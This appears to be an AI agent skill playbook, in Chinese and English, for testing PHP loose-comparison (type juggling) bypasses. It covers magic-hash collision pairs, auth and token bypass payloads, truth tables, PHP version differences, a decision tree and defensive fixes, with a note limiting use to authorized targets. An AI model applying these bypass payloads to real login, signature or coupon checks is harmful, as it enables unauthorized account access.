---
name: type-juggling
description: >-
  PHP type juggling and weak comparison (`==`) bypass. Use when authentication, HMAC/signature checks, or token validation uses loose equality, numeric coercion, or hash comparisons without strict types — common in legacy PHP and CTF-style code paths.
---
> **P3-CORE-SPLIT**：本 playbook 已拆分为薄核心 + 参考文件。完整魔法哈希碰撞对、HMAC 爆破、strcmp/json/intval 技巧与 CTF 模式见 `references/type_juggling_details.md`；本文件只保留**可执行核心**（网页流适配 · 速查 · 路由 · 真值表/指纹 · 决策树）。具体载荷/命令/利用步骤按需 Read 该参考文件。

> **网页流执行适配（落实 sec-workflow §0.1 铁律 #2 · 强制）**：完整约束见 `sec-workflow/references/playbook_contract.md` §网页流适配（secbrowser 唯一底座、RPC 单一真相源 `secbrowser-agent/references/api.md`、禁止手拼重放）。


> **本类 secbrowser 验证思路**：① **成因是"后端弱类型比较"**，所以只在"前端传一种、后端期待另一种"的字段上有戏。优先找：密码/验证码/手机号/token/金额/ID 这几类。
> ② **构造矩阵（每字段把 4 组都试一遍）**：`"1"` vs `1`（字符串 vs 数字）、`true` vs `"true"`、空数组 `[]` vs 空字符串、`0e1` vs `0`（科学计数绕过）、`"0"` vs `0`。JSON 里直接换类型：`{"pwd":true}`、`{"pwd":["x"]}`。
> ③ **判成功信号**：`assert.check {"actual":…,"expect":"登录成功特征","op":"contains"}` —— 真的进入了登录态/越过了比较，而不是仅返回 200。
> ④ **失败换维度**：换**比较运算符方向**（找漏写 `===`、漏 `parseInt`、用 `in_array` 松散）→ 换 PHP 特有坑（`"0e123"=="0e456"`、`"1abc"==1`）→ 换**字段位置**（GET 参数 vs POST JSON vs Cookie）。
> ⑤ **别只测登录**：密码重置、优惠券面额校验、权限字段（`role`）同样吃松散比较。


> **执行契约（照 sec-workflow 执行）**：完整执行契约见 `sec-workflow/references/playbook_contract.md` §执行契约（载荷原样使用、落库前对照 checklist·CWE·OWASP·评级、对齐 `sec-report` §1.1）。

# SKILL: PHP Type Juggling — Weak Comparison & Magic Hash Bypass

> **AI LOAD INSTRUCTION**: PHP `==` coercion, magic hashes (`0e…`), HMAC/hash loose checks, NULL from bad types, and CTF-style `strcmp` / `json_decode` / `intval` tricks. Use strict routing: map the sink (`==` vs `hash_equals`), PHP major version, and whether both operands are attacker-controlled. 中文路由：遇到 PHP 登录/签名/`md5($_GET['x'])==md5($_GET['y'])` 类题目或代码，优先读本 skill；若已用 `hash_equals`/`===` 则本路径通常不成立。

### 速查（基于原文）

- **触发关键词**：PHP 类型杂耍、弱比较(==)、魔法哈希、hash_equals
- **核心检测**：
```text
?a=240610708&b=QNKCDZO
```
- **验证要点**：
  - `'0e…' == '0e…'`（均匹配 `^0e\d+$`）→ 均解析为 0.0，弱比较为 true（魔法哈希碰撞）
  - `'123a' == 123` → 字符串转 int 在首非数字处截断 → true
  - `'php' == 0` 在 PHP 8+ 为 false（PHP 7.x 为 true），须记录版本
  - 防御用 `hash_equals()` 或 `===` 替代 `==`
  - `md5([])`/`sha1([])` 在 PHP 8 抛 TypeError，旧技巧失效

## 0. QUICK START

**First-pass goal**: prove the server branch treats unequal secrets/tokens as equal via coercion, not guess the real password.

### First-pass payloads (auth / token shape)


```text
password[]=x
password=
0
0e12345
240610708
QNKCDZO
true
[]
{"password":true}
admin%00
```

### Minimal PHP probes (local or `php -r` in lab)


```php
<?php
// Loose compare probes — run in target PHP major version if possible
var_dump('0e123' == '0e999');
var_dump('123a' == 123);
var_dump(md5('240610708') == md5('QNKCDZO'));
```

### Routing hints

| 线索 | 下一步 |
|---|---|
| 源码里出现 `==` 比较密码、token、HMAC 结果 | 走 Section 1–3 |
| `md5($a) == md5($b)` 或 `sha1` 松散比较 | Section 2 魔法哈希 |
| `hash_hmac(...) != '0'` 或和 `"0"` 比较 | Section 3 |
| `strcmp`、`json_decode(..., true)`、`intval` | Section 5 |

---

## 1. LOOSE COMPARISON (`==`) — TRUTH TABLE & VERSIONS

PHP compares operands with type juggling unless you use `===` or `hash_equals()` for secrets.

### 1.1 Core examples (strings vs numbers)

| Expression | Result | Mechanism (short) |
|---|---|---|
| `'0010e2' == '1e3'` | **true** | Both strings look numeric → compared as **floats**; both parse to **1000.0** (not zero — common exam trap; see next row for real “both zero”) |
| `'0e462097431906509019562988736854' == '0e830400451993494058024219903391'` | **true** | Both parse as **0.0** in scientific notation |
| `'123a' == 123` | **true** | String cast to int stops at first non-digit → `123` |
| `'abc' == 0` | **true** (PHP **7.x and earlier**) | Non-numeric string compared to int → string becomes `0` |
| `'' == 0` | **true** | Empty string → `0` |
| `'' == false` | **true** | both “falsy” in loose rules |
| `false == NULL` | **true** | loose equality |
| `0 == false` | **true** | loose equality |
| `'' == 0 == false == NULL` | **true** (chain) | Each adjacent pair is **true** under `==` (`''==0`, `0==false`, `false==NULL`) — classic “falsy” chain |
| `'0' == false` | **true** | String `'0'` is the **only** non-empty string that compares as false to boolean |
| `'php' == 0` | **false** (PHP **8+**) | PHP 8: non-numeric string **no longer** equals `0` |

### 1.2 PHP 5 vs 7 vs 8 (high-signal deltas)

| Topic | PHP 5.x / 7.x (typical) | PHP 8.0+ |
|---|---|---|
| `0 == "foo"` | **true** (string → 0) | **false** |
| String-to-number for `"123a"` | Still truncates for `(int)` / numeric compare in many `==` paths | Same idea for numeric strings; **non-numeric** vs int fixed as above |
| `md5([])` / `sha1([])` | May warn / `NULL`-like behavior in older patterns | **TypeError** for wrong types — kills classic `[]` tricks unless error handling collapses to NULL |

**Tester takeaway**: always note **PHP version** from headers, `X-Powered-By`, or fingerprint; a payload that works on PHP 7 may fail on PHP 8.

### 1.3 Safe alternative (defense / verification)

```php
hash_equals((string)$expected, (string)$actual);  // timing-safe, strict string
// or
$expected === $actual;
```
## 6. DECISION TREE

```text
                         +------------------+
                         | PHP loose compare|
                         | or hash == hash? |
                         +--------+---------+
                                  |
                    +-------------+-------------+
                    |                           |
             +------v------+             +------v------+
             | Uses === or |             | Uses == or   |
             | hash_equals |             | strcmp == 0  |
             +------+------+             +------+-------+
                    |                           |
               STOP (likely)              +-----v-----+
                                          | Operand   |
                                          | types?    |
                                          +-----+-----+
                           +--------------+---+--------------+
                           |              |                  |
                    +------v------+ +-----v-----+    +-------v--------+
                    | Both numeric| | One int & |    | Hash digests   |
                    | strings 0e… | | one string|    | both 0e\d+ ?   |
                    +------+------+ +-----+-----+    +-------+--------+
                           |              |                  |
                      MAGIC HASH    STRING/INT           MAGIC HASH
                      COLLISION     JUGGLING             (md5/sha1/…)
                           |              |                  |
                           +------+-------+------------------+
                                  |
                           +------v------+
                           | HMAC / MAC  |
                           | vs "0"      |
                           +------+------+
                                  |
                           brute $data
                           for 0e… digest
                                  |
                           +------v------+
                           | Arrays /    |
                           | json true / |
                           | strcmp([])  |
                           +-------------+
```
### Tool references

| Tool | Use |
|---|---|
| Local `php` CLI | Reproduce `==` behavior for target major version |
| Static code review | Grep `==`, `!=` on crypto outputs; find missing `hash_equals` |
| CTF frameworks | Payload generators for magic hashes and `0e` search |

**Safety & scope**: Use only on **authorized** targets (CTF, lab, written permission). This skill explains **language semantics** for defense and assessment — not a license to attack systems without consent.

---
> 具体类型杂耍载荷 / 碰撞对 / 利用步骤见 `references/type_juggling_details.md`（需要时显式 Read）。
